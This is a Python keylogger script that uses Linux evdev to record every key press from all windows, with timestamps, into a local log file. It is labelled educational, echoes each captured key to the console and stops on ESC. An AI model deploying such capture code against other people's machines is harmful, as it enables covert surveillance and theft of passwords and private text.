"""
keystroke_logger.py
-------------------
Captures keystrokes using Linux evdev (kernel-level input events).
Works on both Wayland and X11. Logs key presses with timestamps.

EDUCATIONAL USE ONLY. Runs only on the user's own machine.
Press ESC to stop at any time.
"""

import datetime
from pathlib import Path
import evdev
from evdev import ecodes


# Map common keycodes to readable characters
KEY_MAP = {
    'KEY_A': 'a', 'KEY_B': 'b', 'KEY_C': 'c', 'KEY_D': 'd',
    'KEY_E': 'e', 'KEY_F': 'f', 'KEY_G': 'g', 'KEY_H': 'h',
    'KEY_I': 'i', 'KEY_J': 'j', 'KEY_K': 'k', 'KEY_L': 'l',
    'KEY_M': 'm', 'KEY_N': 'n', 'KEY_O': 'o', 'KEY_P': 'p',
    'KEY_Q': 'q', 'KEY_R': 'r', 'KEY_S': 's', 'KEY_T': 't',
    'KEY_U': 'u', 'KEY_V': 'v', 'KEY_W': 'w', 'KEY_X': 'x',
    'KEY_Y': 'y', 'KEY_Z': 'z',
    'KEY_1': '1', 'KEY_2': '2', 'KEY_3': '3', 'KEY_4': '4',
    'KEY_5': '5', 'KEY_6': '6', 'KEY_7': '7', 'KEY_8': '8',
    'KEY_9': '9', 'KEY_0': '0',
    'KEY_SPACE': '[SPACE]', 'KEY_ENTER': '[ENTER]',
    'KEY_BACKSPACE': '[BACKSPACE]', 'KEY_TAB': '[TAB]',
    'KEY_LEFTSHIFT': '[SHIFT]', 'KEY_RIGHTSHIFT': '[SHIFT]',
    'KEY_LEFTCTRL': '[CTRL]', 'KEY_RIGHTCTRL': '[CTRL]',
    'KEY_LEFTALT': '[ALT]', 'KEY_RIGHTALT': '[ALT]',
    'KEY_CAPSLOCK': '[CAPSLOCK]', 'KEY_ESC': '[ESC]',
    'KEY_DOT': '.', 'KEY_COMMA': ',', 'KEY_SLASH': '/',
    'KEY_SEMICOLON': ';', 'KEY_APOSTROPHE': "'",
    'KEY_LEFTBRACE': '[', 'KEY_RIGHTBRACE': ']',
    'KEY_MINUS': '-', 'KEY_EQUAL': '=',
}


class KeystrokeLogger:
    """Logs keystrokes using evdev with timestamps to a local log file."""

    def __init__(self, log_path: Path, device_path: str = "/dev/input/event2",
                 stop_event=None):
        self.log_path = Path(log_path)
        self.device_path = device_path
        self.stop_event = stop_event
        self.shift_held = False
        self.log_path.parent.mkdir(parents=True, exist_ok=True)
        self._write(f"\n{'=' * 60}\n[SESSION START] {self._now()}\n{'=' * 60}\n")

    def _now(self) -> str:
        return datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    def _write(self, text: str) -> None:
        with open(self.log_path, "a", encoding="utf-8") as f:
            f.write(text)

    def _format_key(self, keycode: str) -> str:
        """Convert evdev keycode to readable string."""
        char = KEY_MAP.get(keycode, f"[{keycode}]")
        # Handle shift for uppercase
        if self.shift_held and len(char) == 1 and char.isalpha():
            return char.upper()
        return char

    def start(self) -> None:
        print(f"[KeystrokeLogger] Device: {self.device_path}")
        print(f"[KeystrokeLogger] Logging to: {self.log_path}")
        print("[KeystrokeLogger] Press ESC to stop.")
        print("[KeystrokeLogger] Capturing from ALL windows (evdev)...\n")

        try:
            device = evdev.InputDevice(self.device_path)
            print(f"[KeystrokeLogger] Connected to: {device.name}")
        except PermissionError:
            print("[ERROR] Permission denied. Make sure you're in the 'input' group.")
            print("  Run: sudo usermod -aG input $USER")
            print("  Then log out and log back in.")
            return
        except FileNotFoundError:
            print(f"[ERROR] Device not found: {self.device_path}")
            return

        try:
            for event in device.read_loop():
                if event.type == ecodes.EV_KEY:
                    key_event = evdev.categorize(event)
                    keycode = key_event.keycode
                    # Handle list of keycodes (some keys return a list)
                    if isinstance(keycode, list):
                        keycode = keycode[0]

                    # Track shift state
                    if keycode in ('KEY_LEFTSHIFT', 'KEY_RIGHTSHIFT'):
                        if key_event.keystate == key_event.key_down:
                            self.shift_held = True
                        elif key_event.keystate == key_event.key_up:
                            self.shift_held = False
                        continue

                    # Only log key-down events (not releases)
                    if key_event.keystate == key_event.key_down:
                        ts = self._now()
                        key_str = self._format_key(keycode)
                        self._write(f"[{ts}] {key_str}\n")
                        print(f"  captured: {key_str}")

                        # ESC = stop
                        if keycode == 'KEY_ESC':
                            self._write(f"\n[SESSION END] {self._now()} (ESC pressed)\n")
                            if self.stop_event:
                                self.stop_event.set()
                            break
        except KeyboardInterrupt:
            self._write(f"\n[SESSION END] {self._now()} (interrupted)\n")
            print("\n[KeystrokeLogger] Stopped by Ctrl+C.")

    def stop(self):
        pass  # evdev loop exits on ESC or Ctrl+C


# Standalone test mode
if __name__ == "__main__":
    log_file = Path(__file__).parent.parent / "logs" / "keystrokes.log"
    logger = KeystrokeLogger(log_file)
    logger.start()
    print(f"\n[KeystrokeLogger] Done. Check: {log_file}")
